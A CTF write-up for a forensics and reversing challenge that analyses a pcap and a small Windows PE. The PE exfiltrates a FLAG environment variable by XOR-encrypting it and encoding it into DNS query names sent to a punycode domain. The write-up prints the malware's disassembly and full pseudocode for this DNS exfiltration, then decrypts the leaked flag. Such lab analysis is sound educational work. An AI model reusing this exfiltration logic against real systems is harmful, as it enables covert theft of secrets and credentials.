<div align="center">

# Corporate Leak

[![Difficulty](https://img.shields.io/badge/Difficulty-Hard-000000?style=for-the-badge&logoColor=ff0000)]()[![Category](https://img.shields.io/badge/Forensics-000000?style=for-the-badge&logoColor=ff0000)]()[![Category](https://img.shields.io/badge/Reversing-000000?style=for-the-badge&logoColor=ff0000)]()

</div> <br/>

## `./recon`

The story: a company employee downloaded the MAX messenger from a shady site — and apparently something leaked

We got a traffic dump. Opened it in Wireshark and checked the protocol hierarchy

```text
Statistics → Protocol Hierarchy

http        — file transfers
dns         — ~60 queries, some with suspiciously long names
tcp,tls     — background noise
```

Exported all HTTP objects:

```bash
tshark -r corporate_leak.pcapng --export-objects http,./http_objects/

ls ./http_objects/
flag.png  windows  ...
```

<br/>

## `./files`

A `flag.png` image was found being transferred in the dump. Extracted it and ran the standard checks

```bash
exiftool flag.png
strings flag.png | grep -i flag
```

Nothing — no sign of stego or plain text. Moved on

The HTTP objects also contained a `windows` file — clearly the "program from the shady site". That's the main artifact of the task

<br/>

## `./malware`

```bash
file windows

windows: PE32+ executable (GUI) x86-64, for MS Windows
```

A tiny PE (4 KB), no CRT — hand-built, so the disassembly reads like a textbook

Disassembled it and checked the imports:

```bash
objdump -d windows > windows.txt
objdump -x windows | grep -A4 "DLL Name"

DLL Name: KERNEL32.dll
    ExitProcess
    GetEnvironmentVariableA
DLL Name: DNSAPI.dll
    DnsQuery_A
    DnsFree
```

Only 4 imports. The whole idea is visible from the list: *read an environment variable → make a DNS query → exit*. Now let's look at the data sections

<br/>

## `./reversing`

All the constants live in `.rdata` and `.data`. Dumped them:

```bash
objdump -s -j .rdata windows
objdump -s -j .data windows
```

```text
.data @0xc00:
 1c 16 1b 1d ...                      ; 4 bytes — something encrypted

.rdata @0x830:
 78 6e 2d 2d ... "xn--80aacme6cggkk.xn--p1ai"   ; a domain!
.rdata @0x850:
 6d 2a 91 f0 04 5c c3 88              ; 8 bytes — looks like a key
.rdata @0x858:
 "0123456789abcdef"                   ; hex alphabet
```

What about those 4 bytes in `.data`? Right before they are used, the code does `xor al, 0x5a`:

```asm
140001050: movzx eax, byte ptr [rcx + rbx + 0x3000]  ; byte from .data
140001058: xor   al, 0x5a                            ; decrypt
```

`1c161b1d ^ 0x5a = "FLAG"` — the name of an environment variable!

<font color="#ff0000">How the whole malware works</font> — the code is just 9 simple blocks:

**1. Entry point** — calls main, then `ExitProcess(eax)`. Nothing else

**2. Name decryption.** 4 bytes from `.data` are XORed with `0x5A` → the string `"FLAG"`

**3. Reading the secret.** `GetEnvironmentVariableA("FLAG", buf, 112)` — the environment variable value goes into a buffer. Then sanity checks: if the length is 0 or above 111 — silent exit, otherwise the DNS name would exceed the 253-character limit

**4. Encryption.** Every byte of the value is XORed with an 8-byte key from `.rdata+0x2050`. The key is cyclic — byte #8 is encrypted with key byte #0 again (in code: `and eax, 0x7`)

```asm
1400010c6: movzx eax, byte ptr [rax + rbx + 0x2050]  ; key[i % 8]
1400010ce: xor   al, byte ptr [rsp + rcx + 0x30]     ; ^ flag[i]
```

**5. Hex encoding.** Each byte is split into two nibbles, each converted to a character via the table at `.rdata+0x2058`. Output: 2 hex chars per byte

**6. Splitting into DNS labels.** The constant `0x3e` = 62 is the maximum length of a single DNS label! The hex string is cut into chunks of ≤62 chars, a dot `0x2e` is inserted between them, then `cmp rbx, 0xfd` checks that the full name (0xfd = 253) stays within the DNS limit

**7. Failure path** — zero all buffers and return 1

**8. The domain.** 27 bytes from `.rdata+0x2030` are appended: `"xn--80aacme6cggkk.xn--p1ai"` (26 chars + null)

**9. Sending.** The final call:

```asm
140001240: mov   edx, 1              ; query type = 1 = DNS A
140001257: call  0x1400012cb          ; jmp [IAT] → DnsQuery_A
140001268: mov   edx, 1
14000126d: call  0x1400012c5          ; jmp [IAT] → DnsFree
```

The malware doesn't care about the server's answer — it is properly freed via `DnsFree`. The leak has already happened: the secret flew out in the **query name**

After sending, all buffers are zeroed out (`rep stosb`) — an attempt to wipe traces from memory

Full pseudocode:

```c
name = xor(.data, 0x5A);                        // "FLAG"
len  = GetEnvironmentVariableA(name, val, 112);
if (len == 0 || len > 111) return 1;
for (i = 0; i < len; i++) cipher[i] = val[i] ^ key[i % 8];
hex  = to_hex(cipher);                          // via the .rdata table
dns  = chunks(hex, 62).join(".") + ".xn--80aacme6cggkk.xn--p1ai";
DnsQuery_A(dns, DNS_TYPE_A, 0, NULL, &res, NULL);
if (res) DnsFree(res, 1);
memset(everything, 0);                          // cleanup
```

<br/>

## `./dns`

Now we know what to look for in the dump. Filtered DNS by the domain from `.rdata`:

```text
dns.qname contains "xn--p1ai"
```

Found the query — the secret is embedded right in the name:

```text
297fd2bb410e99f30019e2833732a4bb1f75fcc47c03b4b81f41a4af612af0 (62 chars — exactly one "chunk")
c6325df9c36a03b3e45953a09e630380dc2b59ec                       (40 chars)
xn--80aacme6cggkk.xn--p1ai
```

102 hex chars = 51 bytes of ciphertext

<br/>

## `./decrypt`

We already have the key. Reversed the algorithm: concatenated the hex → bytes → XOR with the cyclic key

```python
key  = bytes.fromhex("6d2a91f0045cc388")
data = bytes.fromhex(
    "297fd2bb410e99f30019e2833732a4bb1f75fcc47c03b4b81f41a4af612af0"
    "c6325df9c36a03b3e45953a09e630380dc2b59ec"
)
flag = bytes(b ^ key[i % 8] for i, b in enumerate(data))
print(flag.decode())
```

Flag captured!

```text
DUCKERZ{m3ss3ng3r_m4x_w0rk5_ev3N_wh3n_pl4y1ng_CTFs}
```
